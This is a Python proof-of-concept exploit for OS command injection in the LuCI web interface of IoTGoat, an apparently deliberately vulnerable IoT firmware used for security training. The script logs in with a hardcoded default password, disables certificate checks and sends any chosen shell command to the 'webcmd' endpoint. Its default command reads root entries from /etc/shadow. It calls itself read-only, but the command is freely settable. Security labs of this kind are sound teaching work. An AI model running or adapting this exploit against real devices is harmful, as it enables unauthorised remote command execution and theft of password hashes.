import argparse
import http.cookiejar
import ssl
import urllib.parse
import urllib.request


def main():
    parser = argparse.ArgumentParser(
        description='Non-destructive PoC verification for LuCI webcmd OS command injection.'
    )
    parser.add_argument('--target', default='192.168.116.129', help='Target VM IP (default: 192.168.116.129)')
    parser.add_argument('--username', default='root', help='LuCI username (default: root)')
    parser.add_argument('--password', default='iotgoathardcodedpassword', help='LuCI password')
    parser.add_argument(
        '--cmd',
        default="id; uname -a; cat /etc/shadow | grep -E 'root|iotgoat'",
        help='Read-only command to run via webcmd'
    )
    args = parser.parse_args()

    ssl_context = ssl._create_unverified_context()
    cookie_jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(cookie_jar),
        urllib.request.HTTPSHandler(context=ssl_context)
    )

    login_url = f"https://{args.target}/cgi-bin/luci"
    print(f"[*] Logging into LuCI on {args.target} with {args.username}:{args.password} ...")

    login_params = urllib.parse.urlencode({
        "luci_username": args.username,
        "luci_password": args.password
    }).encode('utf-8')

    req = urllib.request.Request(login_url, data=login_params, headers={"User-Agent": "Mozilla/5.0"})
    resp = opener.open(req)
    print(f"[+] Login response URL: {resp.geturl()}")
    print(f"[+] Session Cookies: {[c.name + '=' + c.value for c in cookie_jar]}")

    webcmd_url = f"https://{args.target}/cgi-bin/luci/admin/iotgoat/webcmd"
    cmd_params = urllib.parse.urlencode({"cmd": args.cmd}).encode('utf-8')

    print(f"[*] Posting command to {webcmd_url} ...")
    cmd_req = urllib.request.Request(webcmd_url, data=cmd_params, headers={"User-Agent": "Mozilla/5.0"})
    cmd_resp = opener.open(cmd_req)
    output = cmd_resp.read().decode('utf-8', errors='ignore')

    print("[+] LIVE RCE COMMAND INJECTION OUTPUT:")
    print("==================================================")
    print(output.strip())
    print("==================================================")


if __name__ == '__main__':
    main()
